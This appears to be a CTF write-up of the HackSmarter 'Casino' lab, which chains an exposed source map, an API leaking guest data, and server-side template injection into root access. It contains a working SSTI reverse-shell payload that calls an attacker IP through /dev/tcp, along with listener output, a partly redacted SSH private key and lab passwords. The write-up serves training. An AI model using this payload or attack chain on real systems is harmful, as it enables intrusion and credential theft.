---
title: HackSmarter - Casino
author: NeoVirex
categories: [CTF]
tags: [CTF, HackSmarter, Linux, Web-sec]
render_with_liquid: false
media_subpath: /images/hacksmarter/hacksmarter_casino
image:
  path: room.webp

description: " A Linux and web exploitation challenge involving API information disclosure, Server-Side Template Injection (SSTI), remote code execution, SSH key discovery, credential hunting, and privilege escalation to root.
running 10.1.101.18"
---

### Recon 
```
PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 62 OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 f0:59:d4:74:d6:6f:fa:dd:f3:90:13:a9:6d:34:d0:e9 (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBKU7dUA8vlem2IiEml2omfqz2ekuOJHH4NAWiUOx6b/6z9Fjj1ajnr7F+PvMsum5Vu9oF6Cnsf5Yhkfd40xkpok=
|   256 33:c8:6d:5c:8a:97:54:cc:68:0f:32:34:d5:4e:2f:fd (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEJ87Gyio/buDJGn2gdoeAMBK0RYQ7XoTCvTN5thoJaC
80/tcp   open  http    syn-ack ttl 61 Werkzeug httpd 3.1.8 (Python 3.10.18)
| http-title: Hack Smarter World - Guest WiFi & Portal
|_Requested resource was /login
| http-methods: 
|_  Supported Methods: GET HEAD OPTIONS
|_http-server-header: Werkzeug/3.1.8 Python/3.10.18
2222/tcp open  ssh     syn-ack ttl 61 OpenSSH 8.4p1 Debian 5+deb11u7 (protocol 2.0)
| ssh-hostkey: 
|   3072 7d:c5:f5:ba:03:3e:f0:76:5c:9d:47:b6:39:b5:c7:a4 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDPPaacRdmjYRrc09e1YOHq8B6HlcsfF9389BldErXZCbOyMVNJEKU4p26qJiI2D3EFCWib/O9xWcWq9OTzNwoj/ejaFm7Kr4m/boJJLBbXxU6jJFRT5JNjnEHqE95c8YY0yVFs1CmIV4KoNCOYdPnIeQ5Exhhr0eAcAUrfOxQP2hcWQH13r4bDl1JTGCP336W5DShrTPWyFir3gVaf3YxvbgyCaY/RZKR38/W4H9ieBP9nm7hf4/00cnSqky8i1aqKxNyHgjKbwsdADfJUoXoTJ+P9P36C9/ZN5TVJAGMfRDUVnq6e0PAeKI+1cmk2cZ/HmTZO9Z7O5Ke+4pmI67Aj5X8tDpAYwX1Qxn4hStc3Bsk8MLtYx1ZwoOL+SXM83qO6F27jTlY+H5poNK7uH0/9GGUQDJpj9SydAIRtJePRv8GFKwb1V7OuFQvtX80LJs0h9LMA5yl+fXlYOiZzQGcGRzcyoxYNEq+XVsMbOo8ItXSmMe5iUTl4A9c6aArM9Bc=
|   256 ed:5d:fa:ea:74:a0:56:b1:39:59:fc:c5:22:1e:5e:bd (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBOYXqo1SuDeYulTFW8dGh/ebvlk4lyYPHwhWKZvP8FVDlpWqPrkqCVEi4aqQF3NGXfcKnQ3WM3Rrcuu0/GveIRU=
|   256 50:31:d9:54:80:42:b8:44:cb:40:66:ea:cf:8f:cf:37 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIIWMtXHyJjYnm4rmwcwMnUic9Cf+9LnaxFSfALdNAzb1
```

## (80) HTTP
![images](thelogin.png)

I try to login it but i can have access.
### FUFF the directory 
using the command.txt

```
dashboard            (Status: 302) [Size: 199] [--> /login]
login                (Status: 200) [Size: 4778]
logout               (Status: 302) [Size: 199] [--> /login]
profile              (Status: 302) [Size: 199] [--> /login]
```

in the page code in the script section thire is a js/app file that is link to the page 
```
<script> src="/static/js/app.min.js"></script>
```
- http:(//)10.1.101.18/static/js/app.min.js
the file is accessible to read the file, and is say 
![images](js-app-min-js.png)
```
function initPortal(){console.log("Hack Smarter World WiFi Gateway Active");}document.addEventListener("DOMContentLoaded",initPortal);
//# sourceMappingURL=app.min.js.map
```
- http:(//)10.1.101.18/static/js/app.min.js.map
```
…/Casino/evidance ❯ cat app.min.js.map    
{ 
	"version": 3, 
	"file": "app.min.js", 
	"sources": ["src/api/roomVerification.js"], 
	"sourcesContent": [ 
		"// Front-Desk Kiosk API verification helper\nasync function checkRoomStatus(roomNum) {\n const res = await fetch('/api/v1/rooms/status?status=occupied');\n return await res.json();\n}"
  ]
}
```

in this file thire is a api point that show the status of the room and the user info too 
![images](api-room-status.png)
```
curl -fsS "http://10.1.101.18/api/v1/rooms/status?status=occupied" -o occupied.json &&
jq -r '.. | objects | .guest_name? // empty' occupied.json > names.txt &&
jq -r '.. | objects | .room_number? // empty' occupied.json > room_numbers.txt
```

we use the name and room id to login and it work 
![images](dashboard.png)

There is no important thing in the page only the `profile and wifi settings`.  in that is have a input space. that we use to change the name. mostly it can accept every thing based.
and we check it with Normal. 
it accepted and process it WORK. so we craft it to make a RCE.

![images](whoami.png)
### RCE in python wab-server

```
{{request.application.__globals__.__builtins__.__import__('os').popen("bash -c 'exec 3<>/dev/tcp/10.200.139.95/4444; exec bash -i <&3 >&3 2>&3' >/dev/null 2>&1 &").read()}}
```
#### shell back 
```
/hacksmarter/Casino ✗ script -q -f -B listern-4444.txt -c 'nc -lnvp 4444'
listening on [any] 4444 ...
connect to [10.200.139.95] from (UNKNOWN) [10.1.101.18] 45024
www-data
bash: cannot set terminal process group (65): Inappropriate ioctl for device
bash: no job control in this shell
bash: /root/.bashrc: Permission denied
www-data@d513df12f845:/app/app$ ls 
ls
__pycache__
app.py
database.py
resort.db
static
templates
www-data@d513df12f845:/app/app$     
```
### Enumeration shell
```
www-data@d513df12f845:/app/app$ ls /home
ls /home
david
george
www-data@d513df12f845:/app/app$ ls -la /home/david
ls -la /home/david
total 20
drwxr-xr-x 2 david david 4096 Dec 11 08:04 .
drwxr-xr-x 1 root  root  4096 Dec 11 08:04 ..
-rw-r--r-- 1 david david  220 Mar 27  2022 .bash_logout
-rw-r--r-- 1 david david 3526 Mar 27  2022 .bashrc
-rw-r--r-- 1 david david  807 Mar 27  2022 .profile
www-data@d513df12f845:/app/app$ ls -la /home/george
ls -la /home/george
total 32
drwxr-xr-x 3 george george 4096 Dec 11 08:04 .
drwxr-xr-x 1 root   root   4096 Dec 11 08:04 ..
-rw-r--r-- 1 george george  786 Dec 11 08:04 .bash_history
-rw-r--r-- 1 george george  220 Mar 27  2022 .bash_logout
-rw-r--r-- 1 george george 3526 Mar 27  2022 .bashrc
-rw-r--r-- 1 george george  807 Mar 27  2022 .profile
drwxr-xr-x 2 george george 4096 Dec 11 08:04 .ssh
-rw-r--r-- 1 george george   39 Dec 11 08:04 user.txt
www-data@d513df12f845:/app/app$ cat /home/george/.ssh/*
cat /home/george/.ssh/*
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDCvDAl5uEuslywPQ8vw3FO6CVWqFfABCgQ5T/ivru2+mDaW/8b9k5Rt86nPSrqJCZS86iws+qadj6gzlJLUIUQHmfkxdn9IOHfyOzaIltrcNPZZ+XdfmqNVaSf84EruZDZeGGTq+ESNRu9gE1PltjuFa5rDeombQ+Azt0Cn/7wlO3CIkjXy4gQDBcMpesLsiWgg9vb9f2EE1JPfHpOKuSsvMdOl1duCvJ0qeV34VyEGvUI7/S6pyWnYkzMy6AbtptRkA11vmpXdCSadpXa1OdVCQygsruWs5mtmmnFeWNj3/QCkExRskM9cC8y824AUeTBRAPSfKWJv4I6y9ZiK6jJ root@d513df12f845
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAABFwAAAAdzc2gtcn
NhAAAAAwEAAQAAAQEAwrwwJebhLrJcsD0PL8NxTuglVqhXwAQoEOU/4r67tvpg2lv/G/ZO
UbfOpz0q6iQmUvOosLPqmnY+oM5SS1CFEB5n5MXZ/SDh38js2iJba3DT2Wfl3X5qjVWkn/
[REDUCTED]
8oEEsPe5FQ2prJ6WTkGyBhGSxlWlW72w7LOFHMjRUg+a4riE7mc08nD0DDEgZQWLEkDKaA
oAeDQHTuUrQBKHeyxnWnKj/0jpBKpTzi9JtVDQ3IMnN8oqw4EAAACBAN2Cg5F/Cca90zS6
py5OXHFAARFwpLqZnnE+L431awpiNX9d66Bwb3xOla5iCF3JNg7gKlFMTR4w8y0KEmHp/V
c9UdCoYsJxhiyIv8Mcc2VaNdF8vhzkOgjHAti95FOGqLwCrCN6Bu5ue2yHu2e7JvAnsy/s
1gI5XWx0LILuymlJAAAAEXJvb3RAZDUxM2RmMTJmODQ1AQ==
-----END OPENSSH PRIVATE KEY-----
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDCvDAl5uEuslywPQ8vw3FO6CVWqFfABCgQ5T/ivru2+mDaW/8b9k5Rt86nPSrqJCZS86iws+qadj6gzlJLUIUQHmfkxdn9IOHfyOzaIltrcNPZZ+XdfmqNVaSf84EruZDZeGGTq+ESNRu9gE1PltjuFa5rDeombQ+Azt0Cn/7wlO3CIkjXy4gQDBcMpesLsiWgg9vb9f2EE1JPfHpOKuSsvMdOl1duCvJ0qeV34VyEGvUI7/S6pyWnYkzMy6AbtptRkA11vmpXdCSadpXa1OdVCQygsruWs5mtmmnFeWNj3/QCkExRskM9cC8y824AUeTBRAPSfKWJv4I6y9ZiK6jJ root@d513df12f845
www-data@d513df12f845:/app/app$ exit
exit
exit
```
### ssh George
```
…/Casino/evidance ✗ ssh -i ssh.key george@10.1.101.18 -p 2222 
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
Linux d513df12f845 7.0.0-1010-aws #10~24.04.1-Ubuntu SMP PREEMPT Mon Jul 27 17:41:33 UTC 2026 x86_64

The programs included with the Debian GNU/Linux system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
permitted by applicable law.
george@d513df12f845:~$ ls
user.txt
george@d513df12f845:~$ cat user.txt 
HSM{[REDUCTED]}
george@d513df12f845:~$ 
```

after access George it just about find the right file to investigate ```
```
george@d513df12f845:~$ cat .bash_history 
cd /var/www/app
ls -la
systemctl status gunicorn
python3 -m pip install -r requirements.txt
tail -f /var/log/syslog
cat /etc/netplan/01-netcfg.yaml
uptime
htop
ifconfig
netstat -tulpn
cd /etc/ssh/
cat sshd_config | grep -v '^#'
cd /home/george
ls -la
ssh-keygen -t rsa -b 2048
cat .ssh/id_rsa.pub >> .ssh/authorized_keys
chmod 644 .ssh/id_rsa
sudo systemctl restart ssh
w
whoami
df -h
free -m
su david
DavidPass2026!#
exit
history -c
mysql -u david -p'DavidPass2026!#' -h 127.0.0.1 resort_db
cd /opt/
ls -la
cat /var/log/provisioning.log
echo "Restarting service..."
python3 app.py
ps aux | grep python
curl http://127.0.0.1/api/v1/rooms/status
curl http://127.0.0.1/login
clear
date
ping -c 4 8.8.8.8
dig hacksmarter.sec
cat /etc/hosts
sudo ufw status
traceroute 10.40.0.1
cd ~
ls -la
george@d513df12f845:~$ mysql -u david -p'DavidPass2026!#' -h 127.0.0.1 resort_db      
-bash: mysql: command not found
george@d513df12f845:~$
george@d513df12f845:~$
```

In the history we have all we need after check every action and file from the history we find the David's password; after that the root password is in the  /var/log/provisioning.log file mostly the ctf given ass in one place. not in real life.
```
george@d513df12f845:~$
george@d513df12f845:~$ cat /etc/netplan/01-netcfg.yaml
cat: /etc/netplan/01-netcfg.yaml: No such file or directory
george@d513df12f845:~$ 
george@d513df12f845:~$ su david
Password: 
david@d513df12f845:/home/george$
david@d513df12f845:/home/george$ 
david@d513df12f845:/home/george$ cat /var/log/provisioning.log
2026-08-01 03:14:02 [INFO] Starting automated cluster provisioning for Hack Smarter World host node...
2026-08-01 03:14:15 [INFO] Configuring network interfaces eth0 (VLAN 402)...
2026-08-01 03:14:22 [INFO] Initializing MariaDB production instance...
2026-08-01 03:14:28 [INFO] Seeding resort guest database tables...
2026-08-01 03:14:30 [SUCCESS] Applied security policy for root access.
2026-08-01 03:14:31 [DEBUG] Saved system root sync credential: R3s0rt_Sup3r_S3cr3t_R00t_2026!
2026-08-01 03:14:35 [INFO] Generating SSH host key certificates...
2026-08-01 03:14:45 [INFO] Deployment completed successfully.
david@d513df12f845:/home/george$ su root
Password: 
root@d513df12f845:/home/george# cat /root/root.txt 
HSM{r3s0[REDUCTED]pwn3d!}
root@d513df12f845:/home/george# 
```
## main idea
Casino demonstrated how multiple security weaknesses can be chained together to compromise a Linux system.

The attack started with API information disclosure through an exposed JavaScript source map, which revealed an endpoint containing guest information. This allowed access to the dashboard, where an SSTI vulnerability provided remote code execution as www-data.
Further enumeration revealed George's SSH private key, allowing us to obtain user access. By examining .bash_history, we discovered David's credentials. Finally, a sensitive credential left in /var/log/provisioning.log allowed us to switch to root and retrieve the root flag.
Key techniques: API information disclosure, source map enumeration, SSTI, RCE, SSH key discovery, credential hunting, and Linux privilege escalation.

The biggest lesson from this machine is that small information disclosure issues can lead to serious consequences when combined with poor credential management and exposed sensitive files.
